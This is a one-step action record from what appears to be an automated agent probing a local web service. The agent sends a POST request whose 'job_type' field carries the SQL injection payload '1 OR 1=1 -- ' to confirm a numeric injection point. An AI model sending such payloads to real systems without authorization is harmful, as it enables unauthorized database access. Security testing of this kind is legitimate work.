# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试纯数字OR 1=1 payload验证数字型注入上下文

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若返回非空数组则确认数字型注入可用","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"job_type\": \"1 OR 1=1 -- \"}","content-type":"application/json","method":"POST","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8000/jobs"},"human_readable_thought":"测试纯数字OR 1=1 payload验证数字型注入上下文","identifier":"test_numeric_or_true_injection","next_movements":[{"id":"test_numeric_context_injection","op":"doing"}]}
```

